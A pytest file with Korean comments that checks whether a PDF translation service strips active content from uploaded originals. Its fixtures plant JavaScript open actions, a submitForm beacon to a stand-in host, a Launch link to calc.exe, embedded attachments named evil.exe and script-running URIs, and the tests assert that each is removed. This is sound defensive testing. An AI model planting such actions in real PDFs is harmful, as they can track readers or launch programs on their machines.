"""번역 PDF는 업로드 원본의 능동 콘텐츠를 싣지 않는다 (감사 security-3).

단일 보기 번역 PDF는 원본을 열어 텍스트만 바꿔 저장해, 원본의 /OpenAction JavaScript·문서
JavaScript·페이지 /AA(this.submitForm 비컨)·첨부 파일·Launch 링크가 그대로 다른 사용자에게
갔다. 내부 이동·URI 링크·목차처럼 읽기에 필요한 것은 그대로 둔다.
"""

from __future__ import annotations

import fitz
import pytest

from app.pipeline.pdf_export import build_dual_pdf, build_translated_pdf

from tests.test_pdf_export import KO_TEXT, _unit_job

_JS = "<</S/JavaScript/JS(app.alert('p5-active'))>>"
_BEACON = "<</S/JavaScript/JS(this.submitForm('http://p5-beacon.invalid/aa'))>>"


def _arm_source(job_dir) -> None:
    """_unit_job의 source.pdf에 능동 콘텐츠를 심는다(텍스트·기하는 그대로)."""
    src = job_dir / "source.pdf"
    staged = job_dir / "armed.pdf"
    doc = fitz.open(src)
    page = doc[0]
    cat = doc.pdf_catalog()
    doc.xref_set_key(cat, "OpenAction", _JS)
    doc.embfile_add("payload.txt", b"bait attachment", filename="payload.txt")
    doc.xref_set_key(cat, "Names/JavaScript", "<</Names [(p5) " + _JS + "]>>")
    doc.xref_set_key(cat, "AcroForm", "<</Fields [] /XFA (<xdp:xdp/>)>>")
    doc.xref_set_key(cat, "PageMode", "/UseAttachments")
    doc.xref_set_key(page.xref, "AA", "<</O " + _BEACON + ">>")
    page.add_file_annot(fitz.Point(40, 40), b"second bait", "bait.txt")
    page.insert_link({"kind": fitz.LINK_LAUNCH, "from": fitz.Rect(40, 600, 140, 620),
                      "file": "calc.exe"})
    page.insert_link({"kind": fitz.LINK_URI, "from": fitz.Rect(40, 640, 140, 660),
                      "uri": "https://doi.org/10.1000/p5"})
    for y in (680, 720):  # 내부 이동 둘 — 아래 것에는 /Next로 JavaScript를 사슬로 단다
        page.insert_link({"kind": fitz.LINK_GOTO, "from": fitz.Rect(40, y, 140, y + 20),
                          "page": 0, "to": fitz.Point(0, 0)})
    doc.set_toc([[1, "Intro", 1]])
    doc.save(staged)
    doc.close()
    doc = fitz.open(staged)
    page = doc[0]
    links = [link for link in page.get_links() if link.get("xref")]
    lowest = max(links, key=lambda link: link["from"].y0)["xref"]
    doc.xref_set_key(lowest, "A/Next", _JS)
    first_item = doc.xref_get_key(doc.pdf_catalog(), "Outlines/First")[1].split()[0]
    doc.xref_set_key(int(first_item), "A", _JS)  # 목차 항목을 누르면 도는 스크립트
    doc.save(src)
    doc.close()
    staged.unlink()


def _all_objects(path) -> str:
    doc = fitz.open(path)
    try:
        return "\n".join(doc.xref_object(x) for x in range(1, doc.xref_length()))
    finally:
        doc.close()


def test_translated_pdf_drops_scripts_actions_and_attachments(tmp_path):
    job_dir = _unit_job(tmp_path)
    _arm_source(job_dir)
    armed = _all_objects(job_dir / "source.pdf")
    for marker in ("app.alert", "submitForm", "/Launch", "/EmbeddedFiles", "/XFA",
                   "/FileAttachment", "/Next"):
        assert marker in armed, marker                          # 픽스처가 실제로 심었다

    result = build_translated_pdf(job_dir, "ko")
    doc = fitz.open(result.path)
    try:
        page = doc[0]
        assert KO_TEXT[:6] in page.get_text().replace("\n", "")  # 번역은 그대로 들어간다
        cat = doc.pdf_catalog()
        assert doc.xref_get_key(cat, "OpenAction")[0] == "null"
        assert doc.xref_get_key(cat, "Names/JavaScript")[0] == "null"
        assert doc.xref_get_key(cat, "Names/EmbeddedFiles")[0] == "null"
        assert doc.xref_get_key(cat, "AcroForm/XFA")[0] == "null"
        assert doc.xref_get_key(cat, "PageMode")[0] == "null"
        assert doc.embfile_count() == 0
        assert doc.xref_get_key(page.xref, "AA")[0] == "null"
        kinds = sorted(link["kind"] for link in page.get_links())
        uris = [link.get("uri") for link in page.get_links() if link["kind"] == fitz.LINK_URI]
        assert uris == ["https://doi.org/10.1000/p5"]            # 인용 링크는 남는다
        assert fitz.LINK_LAUNCH not in kinds
        assert kinds.count(fitz.LINK_GOTO) >= 1                 # 내부 이동도 남는다
        assert [item[1] for item in doc.get_toc()] == ["Intro"]  # 목차 항목은 남는다(동작만 지움)
        for annot in page.annots(types=[fitz.PDF_ANNOT_FILE_ATTACHMENT]):
            assert doc.xref_get_key(annot.xref, "FS")[0] == "null"  # 첨부 아이콘만 남고 파일은 없다
    finally:
        doc.close()
    exported = _all_objects(result.path)
    for marker in ("JavaScript", "app.alert", "submitForm", "/Launch", "calc.exe",
                   "/EmbeddedFile", "/XFA"):
        assert marker not in exported, marker


def test_destination_open_action_and_plain_links_are_kept(tmp_path):
    """목적지(배열)로 연 페이지 지정은 동작이 아니다 — 지우지 않는다."""
    job_dir = _unit_job(tmp_path)
    src = job_dir / "source.pdf"
    doc = fitz.open(src)
    doc.xref_set_key(doc.pdf_catalog(), "OpenAction", f"[{doc[0].xref} 0 R /Fit]")
    doc.saveIncr()
    doc.close()
    result = build_translated_pdf(job_dir, "ko")
    doc = fitz.open(result.path)
    try:
        kind, value = doc.xref_get_key(doc.pdf_catalog(), "OpenAction")
        assert kind == "array" and "/Fit" in value
    finally:
        doc.close()


def test_dual_view_stays_free_of_active_content(tmp_path):
    job_dir = _unit_job(tmp_path)
    _arm_source(job_dir)
    translated = build_translated_pdf(job_dir, "ko")
    dual = build_dual_pdf(job_dir / "source.pdf", translated.path, job_dir / "export.ko.dual.pdf")
    exported = _all_objects(dual)
    for marker in ("JavaScript", "submitForm", "/Launch", "/EmbeddedFile"):
        assert marker not in exported, marker


@pytest.mark.parametrize("value", [
    f"[{_JS}]",
    f"<</Next {_JS}>>",
    f"<</Next [{_JS}]>>",
    f"[[null {_JS}]]",
    "[{action} 0 R]",
    "{array} 0 R",
], ids=["array", "next", "next-array", "nested-array", "array-of-refs", "ref-to-array"])
def test_triggers_that_wrap_their_script_are_removed(tmp_path, value):
    """뷰어(pdf.js)는 트리거 값이 배열이거나 /S 없이 /Next만 있어도 그 안의 스크립트를 돌린다."""
    job_dir = _unit_job(tmp_path)
    src = job_dir / "source.pdf"
    doc = fitz.open(src)
    action, array = doc.get_new_xref(), doc.get_new_xref()
    doc.update_object(action, _JS)
    doc.update_object(array, f"[{action} 0 R]")
    value = value.format(action=action, array=array) if "0 R" in value else value
    page = doc[0]
    widget = fitz.Widget()
    widget.field_name, widget.field_type = "field", fitz.PDF_WIDGET_TYPE_TEXT
    widget.rect, widget.field_value = fitz.Rect(80, 480, 260, 504), "kept value"
    page.add_widget(widget)
    field = next(page.widgets()).xref
    doc.xref_set_key(page.xref, "AA", f"<</O {value}>>")
    doc.xref_set_key(doc.pdf_catalog(), "AA", f"<</WC {value}>>")
    doc.xref_set_key(field, "AA", f"<</K {value}/F {value}>>")
    doc.saveIncr()
    doc.close()
    assert _all_objects(src).count("/AA") == 3                  # 픽스처가 실제로 심었다

    result = build_translated_pdf(job_dir, "ko")
    dual = build_dual_pdf(src, result.path, job_dir / "export.ko.dual.pdf")
    for path in (result.path, dual):
        exported = _all_objects(path)
        for marker in ("/AA", "JavaScript", "app.alert"):
            assert marker not in exported, (path.name, marker)
    with fitz.open(result.path) as doc:
        assert [item.field_value for item in doc[0].widgets()] == ["kept value"]


@pytest.mark.parametrize(("address", "kept"), [
    ("javascript:app.alert(1)", False),
    (" Java\tScript:app.alert(1)", False),
    ("vbscript:x", False),
    ("data:text/html,x", False),
    ("FILE://server/share/x.exe", False),
    ("https://example.com/javascript:guide", True),
    ("mailto:a@example.com", True),
])
def test_links_that_run_scripts_or_open_files_lose_their_address(tmp_path, address, kept):
    job_dir = _unit_job(tmp_path)
    src = job_dir / "source.pdf"
    doc = fitz.open(src)
    page = doc[0]
    page.insert_link({"kind": fitz.LINK_URI, "from": fitz.Rect(80, 600, 200, 620),
                      "uri": "https://placeholder.example"})
    page = doc.reload_page(page)
    link = page.get_links()[-1]["xref"]
    encoded = address.encode().hex()
    doc.xref_set_key(link, "A", f"<</S/URI/URI<{encoded}>>>")
    doc.xref_set_key(doc.pdf_catalog(), "OpenAction", f"<</S/GoTo/D[{page.xref} 0 R /Fit]"
                     f"/Next<</S/URI/URI<{encoded}>>>>>")
    doc.saveIncr()
    doc.close()

    result = build_translated_pdf(job_dir, "ko")
    with fitz.open(result.path) as doc:
        assert len(doc[0].get_links()) == int(kept)
        assert (doc.xref_get_key(doc.pdf_catalog(), "OpenAction")[0] != "null") is kept


_PAYLOAD = b"associated payload bytes " * 40


def _attach_associated_files(job_dir) -> None:
    """/AF(연관 파일)로 카탈로그·페이지·이미지에 첨부를 매단다 — /Names/EmbeddedFiles에는 없다."""
    src = job_dir / "source.pdf"
    staged = job_dir / "associated.pdf"
    doc = fitz.open(src)
    pixmap = fitz.Pixmap(fitz.csRGB, fitz.IRect(0, 0, 8, 8), False)
    pixmap.clear_with(200)
    doc[0].insert_image(fitz.Rect(40, 700, 60, 720), pixmap=pixmap)
    image = doc[0].get_images()[0][0]

    def filespec(name: str, kind: str = "/Type/Filespec") -> int:
        stream = doc.get_new_xref()
        doc.update_object(stream, "<</Type/EmbeddedFile>>")
        doc.update_stream(stream, name.encode() + b" " + _PAYLOAD)
        spec = doc.get_new_xref()
        doc.update_object(
            spec, f"<<{kind}/F({name})/UF({name})/EF<</F {stream} 0 R/UF {stream} 0 R>>"
                  f"/RF<</F[({name}) {stream} 0 R]>>/AFRelationship/Data>>",
        )
        return spec

    doc.xref_set_key(doc.pdf_catalog(), "AF", f"[{filespec('evil.exe')} 0 R]")
    doc.xref_set_key(doc[0].xref, "AF", f"[{filespec('page.exe', '')} 0 R]")
    doc.xref_set_key(image, "AF", f"{filespec('image.exe')} 0 R")
    # /AF가 아닌 경로에 남은 파일 명세도 내용물을 쥐고 있으면 안 된다
    doc.xref_set_key(doc.pdf_catalog(), "PieceInfo", f"<</App {filespec('other.exe')} 0 R>>")
    doc.save(staged)
    doc.close()
    staged.replace(src)


def _streams(path) -> bytes:
    """저장된 파일 자체와 압축을 푼 모든 스트림 — 참조가 끊겼어도 남은 바이트를 찾는다."""
    doc = fitz.open(path)
    try:
        return path.read_bytes() + b"\n".join(
            doc.xref_stream(x) or b"" for x in range(1, doc.xref_length()) if doc.xref_is_stream(x)
        )
    finally:
        doc.close()


def test_translated_pdf_drops_associated_files_and_their_bytes(tmp_path):
    job_dir = _unit_job(tmp_path)
    _attach_associated_files(job_dir)
    armed = _streams(job_dir / "source.pdf")
    for name in (b"evil.exe", b"page.exe", b"image.exe", b"other.exe"):
        assert name + b" " + _PAYLOAD in armed                  # 픽스처가 실제로 심었다

    result = build_translated_pdf(job_dir, "ko")
    assert _PAYLOAD[:25] not in _streams(result.path)
    exported = _all_objects(result.path)
    for marker in ("/EmbeddedFile", "/EF", "/RF", "/AF "):
        assert marker not in exported, marker

    dual = build_dual_pdf(job_dir / "source.pdf", result.path, job_dir / "export.ko.dual.pdf")
    assert _PAYLOAD[:25] not in _streams(dual)


@pytest.mark.parametrize("key", ["F", "UF", "DOS", "Mac", "Unix"])
@pytest.mark.parametrize("inline", [False, True], ids=["indirect", "inline"])
def test_related_files_without_an_embedded_file_are_dropped(tmp_path, key, inline):
    """/EF 없이 /RF(관련 파일)만 단 파일 명세도 내용물을 쥐고 있다."""
    job_dir = _unit_job(tmp_path)
    src = job_dir / "source.pdf"
    with fitz.open(src) as doc:
        stream, spec = doc.get_new_xref(), doc.get_new_xref()
        doc.update_object(stream, "<</Type/EmbeddedFile>>")
        doc.update_stream(stream, _PAYLOAD)
        body = f"<</Type/Filespec/F(kept.txt)/RF<</{key}[(part.bin) {stream} 0 R]>>>>"
        doc.update_object(spec, body)
        # /AF·첨부 주석이 아닌 곳 — 명세 자체는 남는다
        doc.xref_set_key(doc[0].xref, "PieceInfo",
                         f"<</App <</Private {body if inline else f'{spec} 0 R'}>>>>")
        doc.saveIncr()
    assert _PAYLOAD in _streams(src)

    result = build_translated_pdf(job_dir, "ko")
    assert _PAYLOAD[:25] not in _streams(result.path)
    exported = _all_objects(result.path)
    assert "kept.txt" in exported and "part.bin" not in exported


def test_fonts_named_like_removed_keys_keep_their_text(tmp_path):
    """리소스 이름은 만드는 쪽이 정한다 — /AA·/AF·/EF·/RF라는 글꼴을 동작·첨부로 보고 지우지 않는다."""
    job_dir = _unit_job(tmp_path)
    src = job_dir / "source.pdf"
    doc = fitz.open(src)
    font = fitz.Font("helv").buffer
    for index, name in enumerate(("AA", "AF", "EF", "RF")):
        doc[0].insert_font(fontname=name, fontbuffer=font)
        doc[0].insert_text((60, 600 + 30 * index), f"Kept {name} line", fontname=name, fontsize=14)
    # 트리거·관련 파일과 이름이 같은 키(/D — 점선 배열, /F)를 든 그래픽 상태
    kind, value = doc.xref_get_key(doc[0].xref, "Resources")
    owner, path = (int(value.split()[0]), "") if kind == "xref" else (doc[0].xref, "Resources/")
    doc.xref_set_key(owner, f"{path}ExtGState", "<</AA <</Type/ExtGState/D[[3 2] 0]>>"
                                                "/RF <</Type/ExtGState/D[[5 1] 0]/F[(x) 1]>>>>")
    stream = doc[0].get_contents()[-1]
    doc.update_stream(stream, doc.xref_stream(stream) + b"\nq /AA gs 60 40 m 200 40 l S Q"
                      b"\nq /RF gs 60 30 m 200 30 l S Q")
    doc.saveIncr()
    doc.close()

    result = build_translated_pdf(job_dir, "ko")
    dual = build_dual_pdf(src, result.path, job_dir / "export.ko.dual.pdf")
    for path, copies in ((result.path, 1), (dual, 2)):
        doc = fitz.open(path)
        try:
            text = doc[0].get_text().replace("\xa0", " ")
            for name in ("AA", "AF", "EF", "RF"):
                assert text.count(f"Kept {name} line") == copies, (path.name, name)
            dashes = [drawing["dashes"] for drawing in doc[0].get_drawings()]
            for dash in ("[ 3 2 ] 0", "[ 5 1 ] 0"):
                assert dashes.count(dash) == copies, (path.name, dashes)
        finally:
            doc.close()
